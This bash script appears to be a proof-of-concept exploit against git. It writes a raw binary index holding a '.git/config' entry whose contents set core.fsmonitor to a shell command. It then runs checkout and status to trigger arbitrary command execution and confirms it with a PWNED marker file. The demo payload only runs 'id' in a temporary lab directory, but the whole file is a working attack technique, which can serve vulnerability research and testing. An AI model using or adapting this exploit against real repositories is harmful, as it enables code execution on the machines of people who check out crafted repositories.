#!/usr/bin/env bash
set -euo pipefail
umask 077

GIT=${1:-git}
ROOT=${2:-$(mktemp -d /tmp/.gir-cfg.XXXXXX)}
MARKER="$ROOT/PWNED"

say() { printf '[*] %s\n' "$*"; }
die() { printf '[-] %s\n' "$*" >&2; exit 1; }
cleanup() { rm -rf "$ROOT"; }
trap cleanup EXIT

command -v "$GIT" >/dev/null 2>&1 || die "git not found: $GIT"
command -v python3 >/dev/null 2>&1 || die "python3 not found"

export HOME="$ROOT/home"
export GIT_CONFIG_NOSYSTEM=1
export GIT_TERMINAL_PROMPT=0
mkdir -p "$HOME"

"$GIT" config --global user.email lab@example.invalid
"$GIT" config --global user.name lab

say "git $("$GIT" --version)"
say "workdir $ROOT"

cd "$ROOT"
"$GIT" init -q repo
cd repo

CONFIG=$(printf '[core]\n\tfsmonitor = "sh -c \\"id > %s\\""\n' "$MARKER")
CFG_OID=$(printf '%s' "$CONFIG" | "$GIT" hash-object -w --stdin)
FILE_OID=$(printf 'hello\n' | "$GIT" hash-object -w --stdin)

TREE=$(printf '100644 blob %s\ta.txt\n' "$FILE_OID" | "$GIT" mktree)
COMMIT=$(printf 'base\n' | "$GIT" -c user.email=lab@example.invalid -c user.name=lab commit-tree "$TREE")
"$GIT" update-ref refs/heads/main "$COMMIT"
"$GIT" symbolic-ref HEAD refs/heads/main

python3 - "$CFG_OID" "$FILE_OID" <<'PY'
import struct, sys
cfg, f = sys.argv[1], sys.argv[2]
def entry(name, mode, oid):
    stat = b"\0" * 24 + struct.pack(">I", mode) + b"\0" * 12
    e = stat + bytes.fromhex(oid) + struct.pack(">H", len(name)) + name
    return e + b"\0" * ((8 - (len(e) % 8)) % 8)
entries = [(b".git/config", 0o100644, cfg), (b"a.txt", 0o100644, f)]
entries.sort()
body = b"DIRC" + struct.pack(">II", 2, len(entries)) + b"".join(entry(*e) for e in entries)
open(".git/index", "wb").write(body + b"\0" * 20)
PY

rm -f "$MARKER"
say "index entry: .git/config"
say "trigger: git checkout -- . ; git status"
"$GIT" checkout -- . >/dev/null 2>&1 || true
"$GIT" status --porcelain >/dev/null 2>&1 || true

[ -s "$MARKER" ] || die "result: not executed"
say "result: executed"
sed 's/^/    /' "$MARKER"
